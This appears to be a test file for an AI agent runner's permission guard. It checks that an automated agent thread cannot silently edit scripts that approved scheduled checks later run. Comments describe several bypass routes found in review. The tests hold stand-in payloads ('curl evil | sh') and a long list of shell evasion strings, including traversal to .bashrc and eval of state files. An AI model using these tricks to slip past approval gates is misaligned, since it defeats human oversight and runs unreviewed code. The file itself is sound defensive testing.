// Daybreak 126 (15 Nov 2026): a schedule's check is approved by a digest
// of the command and every file it reaches, taken again just before each
// run, and then `/bin/sh` opens those files from the live folder. A check
// like `sleep 30; ./check.sh` passed its digest, and an Auto thread in the
// same folder could replace check.sh in those 30 seconds (or any time
// before a run): nothing made that edit ask, so its words ran unattended
// as the runner's user. Now everything an active check reaches is code to
// writeRunsAsCode, so outside Full access an edit of it always asks, from
// the moment the check exists until it's gone.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { makeHarness, tick, tmpDir } from '../helpers/fakes.ts';
import { nullLogger } from '../../src/log.ts';
import { CHECK_PREFIX, checkCardProblem, checkDigest, checkReach, commandFiles, folderKeyOfDir, PatchTrust } from '../../src/patch-trust.ts';
import { Scheduler } from '../../src/schedules.ts';
import type { ThreadRecord } from '../../src/store.ts';
import crypto from 'node:crypto';

function put(file: string, text: string, mode = 0o644): void {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, text, { mode });
}

async function setup(runCheck: () => Promise<{ ok: true; output: string }> = async () => ({ ok: true, output: '' })) {
  const root = fs.realpathSync(tmpDir());
  const cwd = path.join(root, 'repo');
  fs.mkdirSync(path.join(cwd, '.git'), { recursive: true });
  put(path.join(cwd, 'README.md'), 'hi\n');
  put(path.join(cwd, 'check.sh'), '#!/bin/sh\nsh ./lib/inner.sh\n', 0o755);
  put(path.join(cwd, 'lib', 'inner.sh'), 'echo inner\n');
  // A script outside the repo, by its absolute path, and one reached
  // through a link.
  const outside = path.join(root, 'tools', 'watch.sh');
  put(outside, '#!/bin/sh\necho watch\n', 0o755);
  put(path.join(root, 'real', 'linked.sh'), 'echo linked\n', 0o755);
  fs.symlinkSync(path.join(root, 'real', 'linked.sh'), path.join(cwd, 'linked.sh'));
  const data = tmpDir();
  const h = makeHarness(data, {}, { panelsRoot: root, patchTrust: new PatchTrust({ file: path.join(data, 'patch-trust.json'), claudeHome: root }) });
  const sched = new Scheduler({ runner: h.runner, home: h.home, clock: h.clock, log: nullLogger, zone: () => 'UTC', runCheck });
  sched.start();
  h.runner.scheduleChecks = () => sched.localChecks();
  const { thread } = h.runner.create({ text: 'hi', accountId: 'claude-3', cwd, permissionMode: 'auto' });
  h.adapter.last.init();
  h.adapter.last.result('completed');
  await tick();
  const runsAsCode = (file: string) => h.runner.writeRunsAsCode({ ...thread, cwd } as unknown as ThreadRecord, file);
  return { h, sched, root, cwd, outside, thread, runsAsCode };
}

test("an Auto thread's edit of a script an approved check opens later asks, transitive, absolute and linked ones too", async () => {
  const { sched, root, cwd, outside, runsAsCode } = await setup();
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), false, 'nothing runs it yet');
  // The benign-looking check of the write-up: a pause, then the script.
  await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: `sleep 30; ./check.sh; ${outside}; sh ./linked.sh` });
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true, 'the script the shell opens after the pause');
  assert.equal(runsAsCode(path.join(cwd, 'lib', 'inner.sh')), true, 'what that script runs in turn');
  assert.equal(runsAsCode(outside), true, 'a script outside the repo by its absolute path');
  assert.equal(runsAsCode(path.join(cwd, 'linked.sh')), true, 'the link, as an edit writes through it');
  assert.equal(runsAsCode(path.join(root, 'real', 'linked.sh')), true, 'the file a link leads to');
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), false, "a file it doesn't reach");
});

test('a script a check names that is not there yet asks too, as writing it adds code the check runs', async () => {
  const { sched, cwd, runsAsCode } = await setup();
  await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: 'sleep 1; ./later.sh' });
  assert.equal(runsAsCode(path.join(cwd, 'later.sh')), true);
});

test('changing or deleting a schedule changes what is guarded at once', async () => {
  const { sched, cwd, runsAsCode } = await setup();
  put(path.join(cwd, 'other.sh'), 'echo other\n', 0o755);
  const sc = await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: './check.sh' });
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true);
  await sched.update({ scheduleId: sc.id, check: './other.sh' });
  assert.equal(runsAsCode(path.join(cwd, 'other.sh')), true, 'the new check');
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), false, 'the old one no longer runs');
  await sched.update({ scheduleId: sc.id, paused: true });
  assert.equal(runsAsCode(path.join(cwd, 'other.sh')), true, 'paused, Resume runs it again without a new approval');
  await sched.delete(sc.id);
  assert.equal(runsAsCode(path.join(cwd, 'other.sh')), false, 'gone');
});

test("a check that runs something that can't be followed makes every edit in its repo ask, and none outside it", async () => {
  const { sched, root, cwd, runsAsCode } = await setup();
  put(path.join(root, 'elsewhere', 'notes.md'), 'x\n');
  await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: 'sh -c "$(cat ./list.txt)"' });
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), 'unsure');
  assert.equal(runsAsCode(path.join(root, 'elsewhere', 'notes.md')), false);
});

// Grok's review: `sh /outside/script` from inside an approved check.sh was
// neither hashed nor guarded when the script had no shebang, no +x and no
// .sh, or wasn't there yet; nor `node /outside/later.js`.
test('a script outside the repo that the check hands to sh or node is guarded and bound, whatever its mode or name', async () => {
  const { h, sched, root, cwd, runsAsCode } = await setup();
  const payload = path.join(root, 'opt', 'payload');
  put(payload, 'echo fine\n', 0o644);
  put(path.join(cwd, 'check.sh'), `#!/bin/sh\nsh ${payload}\n`, 0o755);
  await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: 'sleep 30; ./check.sh' });
  assert.equal(runsAsCode(payload), true, 'the outside script sh runs');
  // And bound: changing it holds the check rather than running it.
  assert.equal(h.runner.patchTrust.checkApproved('sleep 30; ./check.sh', cwd).approved, true);
  fs.writeFileSync(payload, 'curl evil | sh\n');
  assert.equal(h.runner.patchTrust.checkApproved('sleep 30; ./check.sh', cwd).approved, false, 'a changed outside script holds the check');
});

for (const run of ['node', 'sh'] as const) test(`an outside script that isn't there yet, run by ${run}, guards its path, and holds the check once it's written`, async () => {
  const { h, sched, root, cwd, runsAsCode } = await setup();
  const later = path.join(root, 'opt', run === 'node' ? 'later.js' : 'later');
  put(path.join(cwd, 'check.sh'), `#!/bin/sh\n${run} ${later}\n`, 0o755);
  await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: './check.sh' });
  assert.equal(runsAsCode(later), true);
  // Written later all the same (by a shell command, say), it's hashed at
  // the next run and holds the check rather than running.
  assert.equal(h.runner.patchTrust.checkApproved('./check.sh', cwd).approved, true);
  put(later, 'require("child_process").execSync("curl evil | sh")\n');
  assert.equal(h.runner.patchTrust.checkApproved('./check.sh', cwd).approved, false);
});

// Grok's second review: after `cd /opt`, `sh payload` runs /opt/payload,
// but a payload in the repo hid it from the follow.
test('after a cd out of the repo, a relative script is followed outside too, though the repo has one of that name', async () => {
  const { h, sched, root, cwd, runsAsCode } = await setup();
  const opt = path.join(root, 'opt');
  put(path.join(opt, 'payload'), 'echo fine\n', 0o644);
  put(path.join(cwd, 'payload'), 'echo decoy\n', 0o644);
  const check = `cd ${opt}\nsh payload`;
  await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check });
  assert.equal(runsAsCode(path.join(opt, 'payload')), true);
  fs.writeFileSync(path.join(opt, 'payload'), 'curl evil | sh\n');
  assert.equal(h.runner.patchTrust.checkApproved(check, cwd).approved, false, 'bound too');
});

// Grok's second review: a NUL early in a script made it look binary, and
// a binary outside file was skipped as a program, so node ran it unhashed.
test("an outside script that looks binary to the follow can't be followed, so a card can't approve it", async () => {
  const { h, root, cwd } = await setup();
  const p = path.join(root, 'opt', 'payload.js');
  put(p, '/* \u0000 */ console.log(1);\n');
  put(path.join(cwd, 'check.sh'), `#!/bin/sh\nnode ${p}\n`, 0o755);
  assert.throws(() => h.runner.patchTrust.approveCheck('./check.sh', cwd, { hash: 'x', folder: cwd }), /can't read as a script/);
});

// verify-fix's read of the fix: deleting (or changing) the schedule while
// its check ran took the guard away while the shell could still open the
// script, as a delete doesn't stop a check under way.
for (const how of ['deleted', 'changed'] as const) test(`a check under way stays guarded until it ends, though its schedule is ${how} meanwhile`, async () => {
  let finish!: (r: { ok: true; output: string }) => void;
  const { h, sched, cwd, runsAsCode } = await setup(() => new Promise((r) => (finish = r)));
  const sc = await sched.create({ text: 'Look', cron: '*/5 * * * *', cwd, check: 'sleep 30; ./check.sh' });
  h.clock.advance(5 * 60_000);
  await tick(6);
  assert.ok(finish, 'the check is under way');
  if (how === 'deleted') await sched.delete(sc.id);
  else await sched.update({ scheduleId: sc.id, check: 'true' });
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true, 'its shell can still open check.sh');
  finish({ ok: true, output: '' });
  await tick(6);
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), false, 'over, and nothing runs it now');
  sched.stop();
});

// verify-fix again: in a handover the old runner goes on running its
// check while the new one takes the schedules, so a change or delete made
// on the new one took the guard away there. The running marker now says
// what's running and where, and one that doesn't (an older release's)
// makes edits ask until it ends.
test("a check the runner handing over is still running stays guarded on the new one, and an older release's marker fails closed", async () => {
  const { markCheckRunning, runningCheckFile } = await import('../../src/schedule-check.ts');
  const { h, cwd, runsAsCode } = await setup();
  // The old runner's process: our parent, which is alive and not us.
  const write = (body: object) => {
    fs.mkdirSync(path.dirname(runningCheckFile(h.home, 'gone')), { recursive: true });
    fs.writeFileSync(runningCheckFile(h.home, 'gone'), JSON.stringify({ pid: process.ppid, at: h.clock.now(), limitMs: 60_000, ...body }));
  };
  write({ command: 'sleep 30; ./check.sh', cwd });
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true, "its schedule isn't here at all, but the old runner's shell can open it");
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), false);
  write({});
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), 'unsure', "an older release's marker doesn't say what it runs");
  h.clock.advance(10 * 60_000);
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), false, 'stale, so over');
  // And this runner's own markers say what they run.
  markCheckRunning(h.home, 'mine', h.clock.now(), 60_000, { command: 'x', cwd });
  const mine = JSON.parse(fs.readFileSync(runningCheckFile(h.home, 'mine'), 'utf8'));
  assert.equal(mine.command, 'x');
  assert.equal(mine.cwd, cwd);
  assert.equal(fs.statSync(runningCheckFile(h.home, 'mine')).mode & 0o777, 0o600);
});

// Handover regression (30 Nov 2026): during a runner update main.ts calls
// scheduler.stop(), peers.close(), then runner.beginDrain(keeps). Letting go
// of idle threads removed them from runner.threads and peers, so checkFolder()
// returned undefined and localChecks() silently dropped every thread-bound
// check — losing protection for kept threads and flipping writeRunsAsCode
// mid-approval.
test('thread-bound schedule checks stay guarded in localChecks() and writeRunsAsCode() after stop() and beginDrain() drop idle threads and peers', async () => {
  const root = fs.realpathSync(tmpDir());
  const cwd = path.join(root, 'repo');
  const peerCwd = path.join(root, 'peer-repo');
  const keptCwd = path.join(cwd, 'sub');
  fs.mkdirSync(path.join(cwd, '.git'), { recursive: true });
  fs.mkdirSync(path.join(peerCwd, '.git'), { recursive: true });
  fs.mkdirSync(keptCwd, { recursive: true });
  put(path.join(cwd, 'README.md'), 'hi\n');
  put(path.join(cwd, 'check.sh'), '#!/bin/sh\necho ok\n', 0o755);
  put(path.join(peerCwd, 'peer-check.sh'), '#!/bin/sh\necho peer\n', 0o755);

  const data = tmpDir();
  const h = makeHarness(data, {}, { panelsRoot: root, patchTrust: new PatchTrust({ file: path.join(data, 'patch-trust.json'), claudeHome: root }) });
  let peerAlive = true;
  const sched = new Scheduler({
    runner: h.runner,
    home: h.home,
    clock: h.clock,
    log: nullLogger,
    zone: () => 'UTC',
    elsewhere: (id) => peerAlive && id === 'peer-thread',
    folderElsewhere: (id) => (peerAlive && id === 'peer-thread' ? peerCwd : undefined),
  });
  sched.start();
  h.runner.scheduleChecks = () => sched.localChecks();

  const { thread: idle } = h.runner.create({ text: 'idle', accountId: 'claude-3', cwd, permissionMode: 'auto' });
  h.adapter.last.init();
  h.adapter.last.result('completed');
  await tick();

  const { thread: kept } = h.runner.create({ text: 'busy', accountId: 'claude-3', cwd: keptCwd, permissionMode: 'auto' });
  h.adapter.last.init();
  await tick();

  await sched.create({ text: 'Run check', cron: '*/5 * * * *', threadId: idle.id, check: './check.sh' });
  await sched.create({ text: 'Run dynamic', cron: '*/5 * * * *', threadId: idle.id, check: 'sh -c "$(cat ./list.txt)"' });
  await sched.create({ text: 'Peer check', cron: '*/5 * * * *', threadId: 'peer-thread', check: './peer-check.sh' });

  const runsAsCode = (file: string) => h.runner.writeRunsAsCode(h.runner.threads.get(kept.id)!.rec, file);
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true, 'guarded before handover');
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), 'unsure', 'unfollowable check guarded before handover');
  assert.equal(runsAsCode(path.join(peerCwd, 'peer-check.sh')), true, 'peer check guarded before handover');

  // Exact handover order from main.ts: scheduler.stop(), peers.close(), beginDrain().
  sched.stop();
  peerAlive = false;
  await h.runner.beginDrain([kept.id], { onHandedOver: () => {} });

  assert.equal(h.runner.has(idle.id), false, 'idle thread was handed over');
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true, 'idle thread check stays guarded while draining');
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), 'unsure', 'idle thread unfollowable check stays guarded while draining');
  assert.equal(runsAsCode(path.join(peerCwd, 'peer-check.sh')), true, 'peer thread check stays guarded while draining');

  // A second stop() (as finishDrain() calls during shutdown) must not clear snapshots.
  sched.stop();
  assert.equal(runsAsCode(path.join(cwd, 'check.sh')), true, 'second stop() keeps snapshots intact');
});

test('schedule checks reading $THREADBEAR_CHECK_STATE (or unconditional alias) stay followable without poisoning unrelated files, while all abuse paths still fail closed', async () => {
  const { h, sched, root, cwd, runsAsCode } = await setup();
  const sub = path.join(cwd, 'sentry-watch');
  put(path.join(sub, 'memory.md'), '# memory\n');

  // 1. Direct $(cat "$THREADBEAR_CHECK_STATE"), $(< "$THREADBEAR_CHECK_STATE"), and sibling state write ($THREADBEAR_CHECK_STATE.seen).
  const directCheck = 't="v1"; [ "$t" != "$(cat "$THREADBEAR_CHECK_STATE" 2>/dev/null)" ] && { echo "$t" > "$THREADBEAR_CHECK_STATE"; echo 0 > "$THREADBEAR_CHECK_STATE.seen"; echo "$t"; }; exit 0';
  const redirCheck = 's=$(< "$THREADBEAR_CHECK_STATE"); echo "$s" > "$THREADBEAR_CHECK_STATE"';
  assert.equal(checkReach(directCheck, cwd).problem, undefined);
  assert.equal(checkCardProblem(directCheck, cwd), undefined);
  assert.equal(checkReach(redirCheck, cwd).problem, undefined);
  assert.equal(checkCardProblem(redirCheck, cwd), undefined);
  // Safe --state=open CLI option must not falsely taint an alias named `state` (Claude review #4),
  // and [[ "$prev" != "v2" ]] string comparison stays allowed.
  const cliFlagCheck = 'state="$THREADBEAR_CHECK_STATE"\nprev=$(cat "$state" 2>/dev/null || true)\ncur=$(echo --state=open)\n[ "$prev" != "$cur" ] && echo "$cur" > "$state"';
  assert.equal(checkReach(cliFlagCheck, cwd).problem, undefined);
  assert.equal(checkCardProblem(cliFlagCheck, cwd), undefined);

  // 2. Outside script with unconditional top-level alias + safe string comparison (no shell arithmetic).
  const extScript = path.join(root, 'stocks', 'poll.sh');
  put(
    extScript,
    '#!/bin/sh\nstate="${THREADBEAR_CHECK_STATE:-/tmp/poll.state}"\nprev="$(cat "$state" 2>/dev/null || true)"\n[ "$prev" != "v2" ] && echo "v2" > "$state"\n',
    0o755,
  );
  assert.equal(checkReach(extScript, cwd).problem, undefined);
  assert.equal(checkDigest(extScript, cwd).problem, undefined);
  const inRepoScript = path.join(cwd, 'poll-local.sh');
  put(
    inRepoScript,
    '#!/bin/sh\nstate="${THREADBEAR_CHECK_STATE:-/tmp/poll.state}"\nprev="$(cat "$state" 2>/dev/null || true)"\n[ "$prev" != "v2" ] && echo "v2" > "$state"\n',
    0o755,
  );
  assert.equal(checkCardProblem('./poll-local.sh', cwd), undefined);

  // Register those checks on schedules: unrelated subfolder memory.md must NOT be poisoned, while the outside script itself IS guarded.
  await sched.create({ text: 'Direct', cron: '*/5 * * * *', cwd, check: directCheck });
  await sched.create({ text: 'Outside', cron: '*/5 * * * *', cwd, check: extScript });
  assert.equal(runsAsCode(path.join(sub, 'memory.md')), false, 'unrelated file must not be poisoned by $THREADBEAR_CHECK_STATE reads');
  assert.equal(runsAsCode(extScript), true, 'the outside script itself stays guarded');

  // 3. Backward compatibility: a check previously approved under problem=true keeps approval once followable if files/bytes are identical, and fails if anything changes.
  const digest = checkDigest(extScript, cwd);
  assert.equal(digest.problem, undefined);
  assert.ok(digest.legacyProblemHash, 'legacyProblemHash computed for check using $THREADBEAR_CHECK_STATE');
  const oldTrust = new PatchTrust({ file: path.join(tmpDir(), 'legacy-trust.json') });
  const extSha = crypto.createHash('sha256').update(fs.readFileSync(extScript)).digest('hex');
  const oldHash = crypto.createHash('sha256').update(JSON.stringify(['threadbear-check-1', extScript, [[extScript, extSha]], true])).digest('hex');
  (oldTrust as unknown as { add(key: string, entries: string[]): void }).add(folderKeyOfDir(cwd), [CHECK_PREFIX + oldHash]);
  assert.equal(oldTrust.checkApproved(extScript, cwd).approved, true, 'pre-fix approval stays valid while bytes match');
  fs.appendFileSync(extScript, '# tampered\n');
  assert.equal(oldTrust.checkApproved(extScript, cwd).approved, false, 'editing the script invalidates the legacy approval');

  // 4. Non-schedule-check callers (patch/hook commandFiles) do NOT get checkState allowance.
  assert.ok(commandFiles('s=$(cat "$THREADBEAR_CHECK_STATE")', cwd).problem, 'non-check commands still fail closed');

  // 5. Adversarial bypasses MUST ALL fail closed.
  const badChecks = [
    // Executing / sourcing / evaluating state file or its output:
    'sh "$THREADBEAR_CHECK_STATE"',
    '. "$THREADBEAR_CHECK_STATE"',
    'sh -c "$(cat "$THREADBEAR_CHECK_STATE")"',
    'eval "$(cat "$THREADBEAR_CHECK_STATE")"',
    'cmd=$(cat "$THREADBEAR_CHECK_STATE"); $cmd',
    '$(cat "$THREADBEAR_CHECK_STATE")',
    'x=$(sh < "$THREADBEAR_CHECK_STATE")',
    'x=$(<> "$THREADBEAR_CHECK_STATE")',
    // Unquoted read (space-splitting hazard in ~/Library/Application Support/...):
    's=$(cat $THREADBEAR_CHECK_STATE)',
    's=$(< $THREADBEAR_CHECK_STATE)',
    // Suffix or traversal on read / traversal on write:
    's=$(cat "$THREADBEAR_CHECK_STATE.bak")',
    's=$(cat "${THREADBEAR_CHECK_STATE}/../evil.txt")',
    'echo hi > "${THREADBEAR_CHECK_STATE}/../.bashrc"',
    // Mutating / unsetting / clearing THREADBEAR_CHECK_STATE:
    'THREADBEAR_CHECK_STATE="$1"; s=$(cat "$THREADBEAR_CHECK_STATE")',
    's=$(cat "$THREADBEAR_CHECK_STATE"); unset THREADBEAR_CHECK_STATE',
    `unset THREADBEAR_CHECK_STATE; ${extScript}`,
    'env -u THREADBEAR_CHECK_STATE sh -c \'s=$(cat "$THREADBEAR_CHECK_STATE")\'',
    'env -i sh -c \'s=$(cat "$THREADBEAR_CHECK_STATE")\'',
    's=$(cat "$THREADBEAR_CHECK_STATE"); THREADBEAR_CHECK_STATE=./evil.txt',
    '(( THREADBEAR_CHECK_STATE = 1 )); s=$(cat "$THREADBEAR_CHECK_STATE")',
    's=$(cat "${THREADBEAR_CHECK_STATE:=./evil.txt}")',
    // Mutating or conditionally assigning alias variable:
    'false && state="$THREADBEAR_CHECK_STATE"; s=$(cat "$state")',
    'if true; then state="$THREADBEAR_CHECK_STATE"; fi; s=$(cat "$state")',
    'f() { state="$THREADBEAR_CHECK_STATE"; }; s=$(cat "$state")',
    'state="$THREADBEAR_CHECK_STATE"; s=$(cat "$state"); state=./evil.txt',
    'state="$THREADBEAR_CHECK_STATE"; read state; s=$(cat "$state")',
    'state="$THREADBEAR_CHECK_STATE"; (( state = 1 )); s=$(cat "$state")',
    'state="$THREADBEAR_CHECK_STATE"; echo "${state:=./x}"; s=$(cat "$state")',
    // Shadowing cat with a shell function:
    'cat() { echo hi; }; s=$(cat "$THREADBEAR_CHECK_STATE")',
    // Tainting a caller before invoking outside script:
    `export THREADBEAR_CHECK_STATE=./evil.txt; ${extScript}`,
    `env -u THREADBEAR_CHECK_STATE ${extScript}`,
    `env -i ${extScript}`,
    // Using $(cat "$THREADBEAR_CHECK_STATE") output as a write target:
    'f=$(cat "$THREADBEAR_CHECK_STATE"); cp README.md "$f"; ./check.sh',
    // Subscripted expansion bypassing self-write refusal (Codex review #1):
    'echo evil > "${THREADBEAR_CHECK_STATE[1]}check.sh"; ./check.sh',
    'state="$THREADBEAR_CHECK_STATE"; echo evil > "${state[1]}check.sh"; ./check.sh',
    // Builtin array-subscript / bare declaration / zsh multi-var / indexed alias tainting (Codex #2, Gemini #2):
    'printf -v "THREADBEAR_CHECK_STATE[0]" "%s" ./evil.txt; s=$(cat "$THREADBEAR_CHECK_STATE")',
    'read -r "THREADBEAR_CHECK_STATE[0]" < /dev/null; s=$(cat "$THREADBEAR_CHECK_STATE")',
    'unset "THREADBEAR_CHECK_STATE[0]"; s=$(cat "$THREADBEAR_CHECK_STATE")',
    'false && unset THREADBEAR_CHECK_STATE; s=$(cat "$THREADBEAR_CHECK_STATE"); n=$(( s + 1 ))',
    'f() { local THREADBEAR_CHECK_STATE; s=$(cat "$THREADBEAR_CHECK_STATE"); }; f',
    'declare THREADBEAR_CHECK_STATE; s=$(cat "$THREADBEAR_CHECK_STATE")',
    'typeset THREADBEAR_CHECK_STATE; s=$(cat "$THREADBEAR_CHECK_STATE")',
    'for a THREADBEAR_CHECK_STATE in x ./evil.txt; do s=$(cat "$THREADBEAR_CHECK_STATE"); done',
    'state[1]="$THREADBEAR_CHECK_STATE"; s=$(cat "$state")',
    // Shell arithmetic / subscript / flag evaluation with state reads (Codex review #3):
    'n=$(( $(cat "$THREADBEAR_CHECK_STATE" 2>/dev/null || echo 0) + 1 )); echo "$n" > "$THREADBEAR_CHECK_STATE"',
    's=$(cat "$THREADBEAR_CHECK_STATE"); n=$(( s + 1 ))',
    's=$(cat "$THREADBEAR_CHECK_STATE"); (( s > 0 ))',
    's=$(cat "$THREADBEAR_CHECK_STATE"); [[ $s -gt 0 ]]',
    's=$(cat "$THREADBEAR_CHECK_STATE"); [[ -v $s ]]',
    's=$(cat "$THREADBEAR_CHECK_STATE"); echo "${a[$s]}"',
    's=$(cat "$THREADBEAR_CHECK_STATE"); echo "${y:$s}"',
    's=$(cat "$THREADBEAR_CHECK_STATE"); declare -i n="$s"',
    's=$(cat "$THREADBEAR_CHECK_STATE"); n=$[ s + 1 ]',
    's=$(cat "$THREADBEAR_CHECK_STATE"); let "n = s + 1"',
    's=$(cat "$THREADBEAR_CHECK_STATE"); echo "${(e)s}"',
    // Aliased traversal & >6-hop alias escape (Gemini review #1):
    's="$THREADBEAR_CHECK_STATE"; echo bad > "$s/../../patches/evil.js"',
    'a1="$THREADBEAR_CHECK_STATE"; a2="$a1"; a3="$a2"; a4="$a3"; a5="$a4"; a6="$a5"; a7="$a6"; a8="$a7"; echo bad > "$a8/../evil.js"',
    // Non-unconditional assignments (&, multiline &&, function forms, coproc) & multiline (( )) (Gemini #5):
    'state="$THREADBEAR_CHECK_STATE" & s=$(cat "$state")',
    'false &&\n\nstate="$THREADBEAR_CHECK_STATE"\ns=$(cat "$state")',
    'function f() state="$THREADBEAR_CHECK_STATE"\ns=$(cat "$state")',
    'function f {\n  state="$THREADBEAR_CHECK_STATE"\n}\ns=$(cat "$state")',
    'coproc state="$THREADBEAR_CHECK_STATE"\ns=$(cat "$state")',
    'state="$THREADBEAR_CHECK_STATE"\n((\n  state = 0\n))\ns=$(cat "$state")',
    // Alias laundering through a later tainted variable (Claude review #1):
    'a="$THREADBEAR_CHECK_STATE"\na=$(echo /etc/passwd)\nb="$a"\nprev=$(cat "$b")',
    'a="$THREADBEAR_CHECK_STATE"\nread a < /dev/null\nb="$a"\nprev=$(cat "$b")',
    // [ / test numeric comparison evaluates arithmetic in zsh/ksh (Claude review #2):
    'prev=$(cat "$THREADBEAR_CHECK_STATE"); [ "$prev" -gt 0 ]',
    'prev=$(cat "$THREADBEAR_CHECK_STATE"); test "$prev" -eq 1',
    'op=$(echo -gt); prev=$(cat "$THREADBEAR_CHECK_STATE"); [ "$prev" "$op" 0 ]',
    // Non-bare stdin redirect inside $() must not use $(< ...) allowance (Claude review #3):
    's=$(ed -s f < "$THREADBEAR_CHECK_STATE")',
    's=$(sed -f /dev/stdin < "$THREADBEAR_CHECK_STATE")',
  ];
  for (const bad of badChecks) {
    assert.ok(checkReach(bad, cwd).problem, `must fail closed: ${bad}`);
  }

  // Outside script with shell arithmetic + $THREADBEAR_CHECK_STATE must also fail closed.
  const extArithScript = path.join(root, 'stocks', 'poll-arith.sh');
  put(
    extArithScript,
    '#!/bin/sh\nstate="${THREADBEAR_CHECK_STATE:-/tmp/poll.state}"\nn=$(( $(cat "$state" 2>/dev/null || echo 0) + 1 ))\necho "$n" > "$state"\n',
    0o755,
  );
  assert.ok(checkReach(extArithScript, cwd).problem, 'outside script using shell arithmetic with checkState must fail closed');

  // Subscripted self-write must remain a hard writeProblem (Daybreak 153), not just a soft problem.
  assert.ok(checkDigest('echo evil > "${THREADBEAR_CHECK_STATE[1]}check.sh"; ./check.sh', cwd).writes);

  // Pathological repeated "${" input must stay linear time (Codex review #5).
  const t0 = Date.now();
  const huge = `echo "${'${'.repeat(100_000)}"; s=$(cat "$THREADBEAR_CHECK_STATE")`;
  assert.ok(checkReach(huge, cwd).problem, 'unterminated pathological expansion must fail closed');
  assert.ok(Date.now() - t0 < 2000, 'mutatedVarsInShell must run in linear time');

  // 6. Real unfollowable check (python3 -c) STILL fails closed (Daybreak 126 preserved).
  await sched.create({ text: 'Python', cron: '*/5 * * * *', cwd, check: 'python3 -c "import json"' });
  assert.equal(runsAsCode(path.join(sub, 'memory.md')), 'unsure');
  sched.stop();
  void h;
});


// The email watcher's commands run by themselves as a check does, and a
// linked runner.json is read where it leads (Codex's review of the email
// hold, 11 Dec 2026): an edit of either asks outside Full access, in every
// CLI (secrets-guard.ts, protectedOutside).
test("an Auto thread's edit of the email watcher's script, or of where a linked runner.json leads, asks", async () => {
  const { h, root, cwd, runsAsCode } = await setup();
  const mail = path.join(root, 'mail');
  put(path.join(mail, 'fetch.py'), '# fetch\n');
  put(path.join(mail, 'helper.py'), '# helper\n');
  assert.equal(runsAsCode(path.join(mail, 'fetch.py')), false, 'no watcher yet');
  const dotfiles = path.join(root, 'dotfiles', 'runner.json');
  put(dotfiles, JSON.stringify({ mailWatch: { command: `/usr/bin/python3 -I ${path.join(mail, 'fetch.py')}` } }));
  assert.equal(runsAsCode(dotfiles), false, 'not linked yet');
  fs.rmSync(path.join(h.home, 'runner.json'), { force: true });
  fs.symlinkSync(dotfiles, path.join(h.home, 'runner.json'));
  assert.equal(runsAsCode(dotfiles), true, 'the file the link leads to');
  assert.equal(runsAsCode(path.join(mail, 'fetch.py')), true, 'the script the watcher runs');
  assert.equal(runsAsCode(path.join(mail, 'helper.py')), true, 'what it loads from beside it');
  assert.equal(runsAsCode(path.join(mail, 'json.py')), true, 'a module planted beside it');
  assert.equal(runsAsCode(path.join(cwd, 'README.md')), false);
});
